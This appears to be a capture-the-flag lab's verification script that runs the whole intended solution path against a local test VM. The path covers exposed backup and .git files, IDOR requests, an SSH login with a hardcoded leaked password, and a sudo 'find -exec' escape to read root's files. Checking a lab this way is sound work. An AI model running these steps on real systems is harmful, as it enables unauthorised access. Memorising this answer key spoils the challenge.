#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step, so any
# NAT/port quirks of this particular qemu test rig never matter --
# what's tested is the same thing a real player would reach once this
# is exported and imported with real (bridged/host-only) networking.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2211
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
DEPLOY_PASSWORD="Palimpsest2017!"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'palimpsest-noob-mvp:$n'.encode(), hashlib.sha256).hexdigest()
print(f'HLC{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

echo "== Flag 1: homepage recon =="
F1=$(SSH "curl -s http://localhost:5000/" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 1 "$F1"

echo "== Flag 2: legacy-admin backup file, still directly served =="
F2=$(SSH "curl -s http://localhost:5000/legacy-admin/backup.php.bak" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 2 "$F2"

echo "== Flag 3: exposed .git history, DEPLOY_NOTES.txt recovered from a deleted commit =="
# The real-world technique: dump the exposed .git over HTTP (same as a
# player would with git-dumper), not a local 'git clone' of the
# filesystem path -- that path is root-owned (built via sudo) and a
# non-root clone of it would hit git's own dubious-ownership guard,
# which isn't the vulnerability being tested here.
scp -i "$KEY" -P "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null \
  "$(dirname "$0")/dump-git-history.py" "$HOST:/tmp/dump-git-history.py" >/dev/null
F3=$(SSH "rm -rf /tmp/dump && mkdir -p /tmp/dump && python3 /tmp/dump-git-history.py" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 3 "$F3"

echo "== Flag 4: IDOR on /api/orders/<id> =="
F4=$(SSH "curl -s http://localhost:5000/api/orders/1004" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 4 "$F4"

echo "== Flag 5: IDOR on /account/<id> (staff account) =="
F5=$(SSH "curl -s http://localhost:5000/account/1" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 5 "$F5"

echo "== Flag 6-7: SSH foothold with the leaked 'deploy' credential =="
SSH "command -v sshpass >/dev/null 2>&1 || sudo apt-get install -y -qq sshpass >/dev/null 2>&1"
F6=$(SSH "sshpass -p '$DEPLOY_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null deploy@localhost cat user.txt")
check 6 "$F6"
F7=$(SSH "sshpass -p '$DEPLOY_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null deploy@localhost cat notes.txt" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 7 "$F7"

echo "== Flag 8: root-only log, read via the 'find' GTFOBins escape =="
F8=$(SSH "sshpass -p '$DEPLOY_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null deploy@localhost 'sudo find /var/log/palimpsest_ops.log -maxdepth 0 -exec cat {} +'" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 8 "$F8"

echo "== Flag 9-10: the same 'find' escape, reading root's own files =="
ROOT_OUT=$(SSH "sshpass -p '$DEPLOY_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null deploy@localhost 'sudo find /root/migration_notes.txt /root/root.txt -maxdepth 0 -exec cat {} +'")
F9=$(echo "$ROOT_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 1p)
F10=$(echo "$ROOT_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 2p)
check 9 "$F9"
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
